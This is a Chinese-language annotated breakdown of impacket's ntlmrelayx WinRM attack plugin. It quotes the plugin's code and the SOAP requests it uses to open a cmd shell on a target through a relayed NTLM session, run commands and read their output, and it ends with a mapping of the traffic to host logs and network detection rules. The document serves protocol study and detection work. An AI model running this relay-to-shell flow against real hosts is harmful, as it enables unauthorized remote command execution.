# 拆解注释：`winrmattack.py` 的 WS-Management 协议交互四步

- 原文件：`上游原文/impacket/impacket/examples/ntlmrelayx/attacks/winrmattack.py`，行范围 26–99（`WinRMShell.__init__` 与创建 shell）、101–200（`onecmd`：命令 + 接收输出）、202–243（`do_exit` 销毁 shell）、249–260（`WINRMAttack.run`）
- 上游与许可：fortra/impacket，commit `0b1d15555abfcc71c9990b84e7a50d5008488107`，**Apache 2.0 改写版**（`上游原文/impacket/LICENSE`）；文件头 1–14 行声明版权 Fortra 2023、作者 Joe Mondloch 与 Aurélien Chalot。
- 说明：仅逐行静态阅读，**未在任何环境运行、未向任何 WinRM 服务发送请求**。注释只解释 SOAP 字段与协议语义，不给出可用目标地址。

## 0. 背景：这份文件做什么

`winrmattack.py` 是 `ntlmrelayx` 的一个 `ProtocolAttack` 插件：当 `ntlmrelayx` 中继得到对某台主机 WinRM 的认证会话后，这个类用该会话在目标上建立 WinRM shell 并执行交互命令。它的价值在于把 **WS-Management 协议的最小交互集** 用四个 SOAP 请求写清楚了：

1. `transfer/Create` 创建 shell（拿到 `ShellId`）；
2. `windows/shell/Command` 提交命令行（拿到 `CommandId`）；
3. `windows/shell/Receive` 拉取 stdout/stderr；
4. `transfer/Delete` 销毁 shell。

## 1. 插件入口与 `PLUGIN_NAMES`（249–260 行）

```python
# winrmattack.py 249–260
class WINRMAttack(ProtocolAttack):
    PLUGIN_NAMES = ["WINRMS"]                        # 250：中继目标协议名（对应 5985 的 WinRM/HTTP）
    def __init__(self, config, WINRMClient, username, target=None, relay_client=None):
        ProtocolAttack.__init__(self, config, WINRMClient, username, target, relay_client)  # 253
        self.tcp_shell = TcpShell()                  # 254：把交互 shell 挂到本地 TCP 端口
    def run(self):
        LOG.info(f"Started interactive WinRMS shell via TCP on 127.0.0.1:{self.tcp_shell.port}")  # 257
        self.tcp_shell.listen()                      # 258
        shell = WinRMShell(self.tcp_shell, self.client)  # 259
        shell.cmdloop()                              # 260
```

## 2. 请求一：`transfer/Create` 创建 shell（49–99 行）

```xml
<!-- winrmattack.py 49–87（原样缩进） -->
<env:Envelope
    xmlns:env="http://www.w3.org/2003/05/soap-envelope"                       <!-- SOAP 1.2 信封 -->
    xmlns:a="http://schemas.xmlsoap.org/ws/2004/08/addressing"                <!-- WS-Addressing 2004/08 -->
    xmlns:w="http://schemas.dmtf.org/wbem/wsman/1/wsman.xsd"                 <!-- WS-Management 头 -->
    xmlns:p="http://schemas.microsoft.com/wbem/wsman/1/wsman.xsd"
    xmlns:rsp="http://schemas.microsoft.com/wbem/wsman/1/windows/shell">     <!-- 微软 shell 扩展 -->
  <env:Header>
    <a:To>http://windows-host:5985/wsman</a:To>                               <!-- 58：目标地址（占位名），默认明文 5985 -->
    <a:Action mustUnderstand="true">
      http://schemas.xmlsoap.org/ws/2004/09/transfer/Create                  <!-- 66：创建资源（shell） -->
    </a:Action>
    <w:ResourceURI mustUnderstand="true">
      http://schemas.microsoft.com/wbem/wsman/1/windows/shell/cmd            <!-- 69：cmd shell 的资源 URI -->
    </w:ResourceURI>
    <w:OperationTimeout>PT20S</w:OperationTimeout>                           <!-- 71：20 秒操作超时 -->
    <w:MaxEnvelopeSize mustUnderstand="true">153600</w:MaxEnvelopeSize>      <!-- 72：单条 SOAP 最大 150 KB -->
    <w:OptionSet>
      <w:Option Name="WINRS_NOPROFILE">FALSE</w:Option>                      <!-- 74：加 /noprofile 的开关，FALSE=加载配置 -->
      <w:Option Name="WINRS_CODEPAGE">437</w:Option>                         <!-- 75：代码页 437 -->
    </w:OptionSet>
  </env:Header>
  <env:Body>
    <rsp:Shell>
      <rsp:InputStreams>stdin</rsp:InputStreams>                              <!-- 82：开启 stdin 流 -->
      <rsp:OutputStreams>stdout stderr</rsp:OutputStreams>                    <!-- 83：接收 stdout/stderr -->
    </rsp:Shell>
  </env:Body>
</env:Envelope>
```

```python
# winrmattack.py 89–99
headers = {"Content-Length": len(initiate_shell), "Content-Type": "application/soap+xml;charset=UTF-8"}  # 89–92
self.client.request("POST", "/wsman", headers=headers, body=initiate_shell)   # 94：HTTP POST，路径 /wsman
res = self.client.getresponse()                                              # 95
if match := re.search(r'<w:Selector\s+Name="ShellId">(.*?)</w:Selector>', res.read().decode()):  # 98
    self.shell_id = match.group(1)                                           # 99：存入 ShellId
```

`WINRS_NOPROFILE=FALSE` 与 `WINRS_CODEPAGE=437` 这两个 `Option` 是微软 `winrs` 客户端的默认值（见 `上游原文/win32/desktop-src/WinRM/remote-shell-infrastructure-improvements.md` 对 shell 的 `Options` 字段说明），可以被当作协议层的弱指纹；真正强的是 **`ResourceURI` 固定为 `.../windows/shell/cmd`** 与 `ShellId` 选择器的使用，这是所有 WinRM 远端 shell（含 `winrs`、`evil-winrm`、`Enter-PSSession`）共有的。

## 3. 请求二与三：`Command` + `Receive`（112–200 行）

```xml
<!-- winrmattack.py 120–139（节选） -->
<a:To>http://windows-host:5985/wsman</a:To>
<a:Action mustUnderstand="true">
  http://schemas.microsoft.com/wbem/wsman/1/windows/shell/Command          <!-- 125：命令动作 -->
</a:Action>
<w:SelectorSet>
  <w:Selector Name="ShellId">{self.shell_id}</w:Selector>                  <!-- 132：选择上一步创建的 shell -->
</w:SelectorSet>
<env:Body>
  <rsp:CommandLine>
    <rsp:Command>{command}</rsp:Command>                                   <!-- 137：命令文本 -->
  </rsp:CommandLine>
</env:Body>
```

```python
# winrmattack.py 143–151
self.client.request("POST", "/wsman", headers={...}, body=execute_command_xml)  # 143–146
response = self.client.getresponse(); body = response.read().decode()          # 148–149
command_id = re.search(r"<rsp:CommandId>(.*?)</rsp:CommandId>", body).group(1) # 151：拿 CommandId
```

```xml
<!-- winrmattack.py 164–178（节选） -->
<a:Action mustUnderstand="true">
  http://schemas.microsoft.com/wbem/wsman/1/windows/shell/Receive          <!-- 165：拉取输出 -->
</a:Action>
<w:SelectorSet>
  <w:Selector Name="ShellId">{self.shell_id}</w:Selector>                  <!-- 172 -->
</w:SelectorSet>
<env:Body>
  <rsp:Receive>
    <rsp:DesiredStream CommandId="{command_id}">stdout stderr</rsp:DesiredStream>  <!-- 177：指定 CommandId -->
  </rsp:Receive>
</env:Body>
```

```python
# winrmattack.py 192–200
matches = re.findall(r'<rsp:Stream Name="stdout"[^>]*>(.*?)</rsp:Stream>', body)  # 192：抓 stdout 流
for match in matches:
    command_output = base64.b64decode(match).decode("utf-8", errors="ignore").strip()  # 195：base64 解码
    if command_output: print(command_output)                                          # 197
```

要点：`Receive` 的响应里 `<rsp:Stream Name="stdout">` 是 **base64 分片**，且流是按 `CommandId` 的；这一步是轮询式的（真实客户端在 `CommandState` 为 `Running` 时会重复发 `Receive`），本文件为演示只发一次，因此长命令可能只拿到部分输出。`Command` 与 `Receive` 都是 `POST /wsman` + `Content-Type: application/soap+xml;charset=UTF-8`，HTTP 层的可见性在于：**所有动作复用同一 URL `/wsman`，只能靠 SOAP Body 里的 Action 区分**——这正是 Suricata/Zeek 等网络侧规则难以只靠 URL 判别 WinRM 命令执行、需要看 XML 内容的原因。

## 4. 请求四：`transfer/Delete` 销毁 shell（202–243 行）

```python
# winrmattack.py 202–243（节选）
def do_exit(self):
    # This request is used to clean up the previously used ShellID           # 203
    destroy_shell = f'''... <a:To>http://windows-host:5985/wsman</a:To>        # 211
        <a:Action mustUnderstand="true">
          http://schemas.xmlsoap.org/ws/2004/09/transfer/Delete             # 216：删除 shell 资源
        </a:Action>
        <w:SelectorSet><w:Selector Name="ShellId">{self.shell_id}</w:Selector></w:SelectorSet>  # 222–224
        ... <env:Body/>'''
    self.client.request("POST", "/wsman", headers=headers, body=destroy_shell)  # 235
    res = self.client.getresponse(); res.read()                                # 236–237
    LOG.info("WinRM shell destroyed successfully. You can now leave the NC shell :)")  # 242
```

## 5. 与 WinRM 官方文档的对应与检测映射

- `上游原文/win32/desktop-src/WinRM/ws-management-protocol.md:20` 说明 WS-Management 是“基于 HTTPS 的 SOAP over HTTP，使用 SOAP 1.2 + WS-Addressing/Transfer/Enumeration/Eventing”——本文件的 `xmlns:env`（SOAP 1.2）、`a:To`/`a:Action`/`a:MessageID`（WS-Addressing 2004/08）、`transfer/Create` 与 `transfer/Delete`（WS-Transfer）逐一对应。
- `WinRM/remote-shell-infrastructure-improvements.md:21-89` 列出了 shell manager 保存的字段（`ShellId`、`Environment`、`WorkingDirectory`、`ResourceURI`、`IdleTimeout`、`InputStreams`、`OutputStreams`、`IdleTime`、`UserId`），网络侧只能看到 `ShellId` 与 `ResourceURI`，其余在主机侧。
- 主机侧检测点：`Microsoft-Windows-WinRM/Operational`（`POST /wsman` 触发的 shell 创建/命令/删除，事件 6 类“WSMan 收到请求”与 15、90、91 等）；`wsmprovhost.exe` 作为 `cmd.exe`/`powershell.exe` 的父进程（4688 / Sysmon 1）；WinRM 的配置与 listener（`installation-and-configuration-for-windows-remote-management.md:25-26,43-48`）；配额（`quotas.md:30,88,94`）导致的拒绝与超时。网络侧检测点：5985/5986 上的 HTTP，`POST /wsman` 的 `Content-Type: application/soap+xml`，SOAP Body 里 `windows/shell/Command` 与 `windows/shell/Receive` 字符串。
- 盲区：HTTPS（5986）加密后内容不可见，只剩 TLS 流与会话特征；本文件只走明文 5985，因此它的 SOAP 内容才是可被 Suricata 规则匹配的。此外 `WinRM/events.md:17` 不是 WinRM 操作日志，不要把它当作本节的日志来源。
